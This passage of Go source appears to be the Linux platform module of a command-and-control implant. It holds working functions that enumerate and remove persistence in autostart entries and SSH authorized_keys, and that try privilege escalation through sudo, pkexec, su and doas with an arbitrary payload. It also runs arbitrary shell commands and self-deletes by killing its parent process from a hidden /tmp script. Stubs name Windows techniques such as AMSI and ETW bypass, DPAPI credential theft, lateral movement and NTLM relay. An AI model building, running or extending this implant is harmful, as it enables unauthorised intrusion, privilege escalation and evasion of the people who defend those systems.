	// Check XDG autostart
	home := os.Getenv("HOME")
	if home != "" {
		autostartDir := filepath.Join(home, ".config", "autostart")
		sb.WriteString("\n--- XDG Autostart ---\n")
		if entries, err := os.ReadDir(autostartDir); err == nil {
			for _, entry := range entries {
				desktopPath := filepath.Join(autostartDir, entry.Name())
				if data, err := os.ReadFile(desktopPath); err == nil {
					sb.WriteString(fmt.Sprintf("[+] %s\n%s\n", desktopPath, string(data)))
				}
			}
		} else {
			sb.WriteString("(no autostart directory)\n")
		}

		// Check SSH authorized_keys
		sshDir := filepath.Join(home, ".ssh")
		authFile := filepath.Join(sshDir, "authorized_keys")
		sb.WriteString("\n--- SSH Authorized Keys ---\n")
		if data, err := os.ReadFile(authFile); err == nil {
			lines := strings.Split(string(data), "\n")
			for _, line := range lines {
				if strings.TrimSpace(line) != "" && !strings.HasPrefix(line, "#") {
					sb.WriteString(fmt.Sprintf("[+] %s\n", line))
				}
			}
		} else {
			sb.WriteString("(not found)\n")
		}
	}

	return sb.String()
}

func removePersistence(method string, args string) string {
	method = strings.ToLower(strings.TrimSpace(method))
	switch method {
	case "systemd", "service":
		serviceName := sanitizeLabel(persistencePrefix)
		if args != "" {
			serviceName = args
		}
		var errs []string
		for _, s := range [][]string{
			{"systemctl", "stop", serviceName},
			{"systemctl", "disable", serviceName},
		} {
			if out, err := exec.Command(s[0], s[1:]...).CombinedOutput(); err != nil {
				errs = append(errs, fmt.Sprintf("%s: %v %s", strings.Join(s, " "), err, string(out)))
			}
		}
		unitPath := fmt.Sprintf("/etc/systemd/system/%s.service", serviceName)
		if err := os.Remove(unitPath); err != nil && !os.IsNotExist(err) {
			errs = append(errs, fmt.Sprintf("remove %s: %v", unitPath, err))
		}
		if out, err := exec.Command("systemctl", "daemon-reload").CombinedOutput(); err != nil {
			errs = append(errs, fmt.Sprintf("daemon-reload: %v %s", err, string(out)))
		}
		if len(errs) > 0 {
			return fmt.Sprintf("persistence: systemd cleanup incomplete: %s", strings.Join(errs, "; "))
		}
		return fmt.Sprintf("persistence: systemd service %s removed", serviceName)
	case "ssh", "ssh_authorized_keys":
		home := os.Getenv("HOME")
		if home == "" {
			return "persistence: HOME not set"
		}
		authFile := filepath.Join(home, ".ssh", "authorized_keys")
		if args != "" {
			data, err := os.ReadFile(authFile)
			if err != nil {
				return fmt.Sprintf("persistence: failed to read authorized_keys: %v", err)
			}
			var newLines []string
			for _, line := range strings.Split(string(data), "\n") {
				if !strings.Contains(line, args) {
					newLines = append(newLines, line)
				}
			}
			if err := os.WriteFile(authFile, []byte(strings.Join(newLines, "\n")), 0600); err != nil {
				return fmt.Sprintf("persistence: failed to update authorized_keys: %v", err)
			}
			return "persistence: SSH key removed from authorized_keys"
		}
		return "persistence: specify key fragment to remove from authorized_keys"
	case "typelib", "logon_script":
		return "persistence: " + method + " is a Windows-only method"
	default:
		return removePersistenceLinux()
	}
}

func uacBypass(method, payload string) (string, error) {
	if payload == "" {
		payload = "whoami"
	}

	method = strings.ToLower(strings.TrimSpace(method))
	switch method {
	case "sudo", "sudo_nopasswd":
		// Try sudo with NOPASSWD first
		out, err := runShell(fmt.Sprintf("sudo -n %s", payload), "")
		if err == nil {
			return fmt.Sprintf("uac_bypass: sudo (NOPASSWD) succeeded\n%s", out), nil
		}
		return fmt.Sprintf("uac_bypass: sudo NOPASSWD failed: %v\n%s", err, out), err

	case "pkexec":
		out, err := runShell(fmt.Sprintf("pkexec %s", payload), "")
		if err == nil {
			return fmt.Sprintf("uac_bypass: pkexec succeeded\n%s", out), nil
		}
		return fmt.Sprintf("uac_bypass: pkexec failed: %v\n%s", err, out), err

	case "su", "su_root":
		// su with password - will likely fail without password input
		out, err := runShell(fmt.Sprintf("echo '%s' | su - root -c '%s' 2>/dev/null", payload, payload), "")
		if err == nil && !strings.Contains(out, "Authentication failure") {
			return fmt.Sprintf("uac_bypass: su succeeded\n%s", out), nil
		}
		// Try without password (if running as root already)
		out, err = runShell(fmt.Sprintf("su -c '%s'", payload), "")
		if err == nil {
			return fmt.Sprintf("uac_bypass: su (no password) succeeded\n%s", out), nil
		}
		return fmt.Sprintf("uac_bypass: su failed: %v", err), err

	case "doas":
		out, err := runShell(fmt.Sprintf("doas %s", payload), "")
		if err == nil {
			return fmt.Sprintf("uac_bypass: doas succeeded\n%s", out), nil
		}
		return fmt.Sprintf("uac_bypass: doas failed: %v\n%s", err, out), err

	case "polkit", "pkaction":
		// Check polkit version for known vulns
		verOut, _ := runShell("pkaction --version 2>/dev/null || pkcheck --version 2>/dev/null", "")
		return fmt.Sprintf("uac_bypass: polkit version: %s\nUse privesc_check for CVE-2021-4034 (pkexec) and CVE-2022-0847 (Dirty Pipe)", verOut), nil

	case "all":
		var sb strings.Builder
		sb.WriteString("=== UAC Bypass Attempts (Linux) ===\n\n")
		sb.WriteString("--- sudo ---\n")
		if out, err := runShell(fmt.Sprintf("sudo -n %s 2>&1", payload), ""); err == nil {
			sb.WriteString(fmt.Sprintf("[+] SUCCESS\n%s\n", out))
		} else {
			sb.WriteString(fmt.Sprintf("[-] Failed: %v\n", err))
		}
		sb.WriteString("\n--- pkexec ---\n")
		if out, err := runShell(fmt.Sprintf("pkexec %s 2>&1", payload), ""); err == nil {
			sb.WriteString(fmt.Sprintf("[+] SUCCESS\n%s\n", out))
		} else {
			sb.WriteString(fmt.Sprintf("[-] Failed: %v\n", err))
		}
		sb.WriteString("\n--- doas ---\n")
		if out, err := runShell(fmt.Sprintf("doas %s 2>&1", payload), ""); err == nil {
			sb.WriteString(fmt.Sprintf("[+] SUCCESS\n%s\n", out))
		} else {
			sb.WriteString("[-] doas not available or failed\n")
		}
		return sb.String(), nil

	default:
		return "", fmt.Errorf("uac_bypass: unknown method '%s' on Linux (supported: sudo, pkexec, su, doas, polkit, all)", method)
	}
}

func executeNetCommand(cmd string) string {
	// Linux network commands: ifconfig, ip, ss, netstat, arp
	cmd = strings.ToLower(strings.TrimSpace(cmd))

	switch {
	case cmd == "" || cmd == "help" || cmd == "?":
		return `Available Linux network commands:
  ifconfig       - Show network interfaces
  ip addr        - Show IP addresses
  ip route       - Show routing table
  ss             - Show socket statistics
  netstat        - Show network connections
  arp            - Show ARP cache
  iptables       - Show firewall rules (requires root)
  dns            - Show DNS config (/etc/resolv.conf)
  hosts          - Show /etc/hosts`

	case cmd == "ifconfig":
		out, _ := runShell("ifconfig 2>/dev/null || ip addr 2>/dev/null", "")
		return out

	case cmd == "ip addr":
		out, _ := runShell("ip addr 2>/dev/null", "")
		return out

	case cmd == "ip route" || cmd == "route":
		out, _ := runShell("ip route 2>/dev/null || route -n 2>/dev/null", "")
		return out

	case cmd == "ss" || cmd == "netstat":
		out, _ := runShell("ss -tunap 2>/dev/null || netstat -tunap 2>/dev/null", "")
		return out

	case cmd == "arp":
		out, _ := runShell("arp -n 2>/dev/null || ip neigh 2>/dev/null", "")
		return out

	case cmd == "iptables":
		out, _ := runShell("iptables -L -n -v 2>/dev/null", "")
		if out == "" {
			out = "(requires root)\n"
		}
		return out

	case cmd == "dns" || cmd == "resolv":
		data, _ := os.ReadFile("/etc/resolv.conf")
		return string(data)

	case cmd == "hosts":
		data, _ := os.ReadFile("/etc/hosts")
		return string(data)

	default:
		// Try running as a shell command
		out, err := runShell(cmd, "")
		if err != nil {
			return fmt.Sprintf("net: unknown command: %s (supported: ifconfig, ip addr, ip route, ss, netstat, arp, iptables, dns, hosts)", cmd)
		}
		return out
	}
}

func amsiBypass() string {
	return "not supported on Linux"
}
func amsiSessionBypass() string {
	return "not supported on Linux"
}

func etwBypass() string {
	return "not supported on Linux"
}
func etwNtTraceEvent() string {
	return "not supported on Linux"
}

func blockDLLs() string {
	return "not supported on Linux"
}

func unhookNtdll() string {
	return "not supported on Linux"
}

func protectProcess() string {
	return "not supported on Linux"
}

// selfDelete creates a cleanup script that removes the binary and process.
func selfDelete() string {
	script := "#!/bin/sh\nrm -f /proc/$PPID/exe 2>/dev/null\nkill -9 $PPID 2>/dev/null\nrm -f \"$0\""
	tmpFile := "/tmp/.fc_cleanup.sh"
	// #nosec G306 -- self-delete must execute the script it writes.
	if err := os.WriteFile(tmpFile, []byte(script), 0755); err != nil { // #nosec G306
		return "self-delete: failed to write script: " + err.Error()
	}
	if err := exec.Command("/bin/sh", tmpFile).Start(); err != nil {
		return "self-delete: failed to start cleanup: " + err.Error()
	}
	return "self-delete: cleanup script launched"
}

func wipeEventLog() string {
	return "not supported on Linux"
}

func wipeTracks() string {
	return "not supported on Linux"
}

func selfUpdateWindows(exe, tmpPath string) string {
	return ""
}

func lateralWMI(target, user, pass, cmd string) (string, error) {
	return "", fmt.Errorf("lateral movement is Windows-only")
}
func lateralWinRM(target, user, pass, cmd string) (string, error) {
	return "", fmt.Errorf("lateral movement is Windows-only")
}
func lateralPsexec(target, user, pass, cmd string) (string, error) {
	return "", fmt.Errorf("lateral movement is Windows-only")
}
func lateralDCOM(target, user, pass, cmd string) (string, error) {
	return "", fmt.Errorf("lateral movement is Windows-only")
}
func lateralSCF(targetShare string) (string, error) {
	return "", fmt.Errorf("SCF hash capture is Windows-only")
}
func netScanSMB(cidr string) (string, error) {
	return "", fmt.Errorf("SMB scanning is Windows-only")
}
func netEnumHosts(domain string) (string, error) {
	return "", fmt.Errorf("host enumeration is Windows-only")
}

func dpapiMasterKey() (string, error) {
	return "", fmt.Errorf("DPAPI is Windows-only")
}
func dpapiBlob(filePath string) (string, error) {
	return "", fmt.Errorf("DPAPI is Windows-only")
}
func dpapiBrowser() (string, error) {
	return "", fmt.Errorf("DPAPI browser decryption is Windows-only")
}
func lsaBypass() (string, error) {
	return "", fmt.Errorf("LSA bypass is Windows-only")
}
func adcsFind() (string, error) {
	return "", fmt.Errorf("AD CS enumeration is Windows-only")
}
func adcsRequest(template string) (string, error) {
	return "", fmt.Errorf("AD CS certificate request is Windows-only")
}
func shadowCreds(target string) (string, error) {
	return "", fmt.Errorf("shadow credentials are Windows-only")
}
func ldapQuery(filter string) (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}
func ldapUsers() (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}
func ldapGroups() (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}
func ldapComputers() (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}
func ldapSPN() (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}
func ldapACL() (string, error) {
	return "", fmt.Errorf("LDAP queries are Windows-only")
}

func selfUpdateLinux(exe, tmpPath string) string {
	tmpScript := exe + ".update.sh"
	if err := os.WriteFile(tmpScript, []byte(buildUnixUpdateScript(exe, tmpPath)), 0600); err != nil {
		return "failed to write update script: " + err.Error()
	}
	cmd := exec.Command("/bin/sh", "-c", "nohup "+shellQuote(tmpScript)+" >/dev/null 2>&1 &")
	if err := cmd.Start(); err != nil {
		return "failed to start updater: " + err.Error()
	}
	scheduleUpdateExit()
	return "self-update: verified binary staged; supervisor will replace, health-check and roll back on failure"
}

func selfUpdateDarwin(exe, tmpPath string) string { return "" }

// NTLM relay & coerce stubs
func coercePrinterBug(target, listenAddr string) (string, error) {
	return "", fmt.Errorf("coerce attacks are Windows-only")
}
func coercePetitPotam(target, listenAddr string) (string, error) {
	return "", fmt.Errorf("coerce attacks are Windows-only")
}
func coerceDFSCoerce(target, listenAddr string) (string, error) {
	return "", fmt.Errorf("coerce attacks are Windows-only")
}
func startNTLMRelay(listenAddr, forwardTarget string) (string, error) {
	return "", fmt.Errorf("NTLM relay is Windows-only")
}
func stopNTLMRelay() (string, error) {
	return "", fmt.Errorf("NTLM relay is Windows-only")
}

func initCLRHosting() bool { return false }

func executeAssemblyInProcess(assemblyData []byte, args string) (string, error) {
	return "", fmt.Errorf("CLR execute-assembly is Windows-only")
}

func handleCLRExecAssembly(task Task, res *TaskResult) {
	res.Error = "clr_exec_assembly is Windows-only"
}

func handleCLRPowerShell(task Task, res *TaskResult) {
	res.Error = "clr_powershell is Windows-only"
}
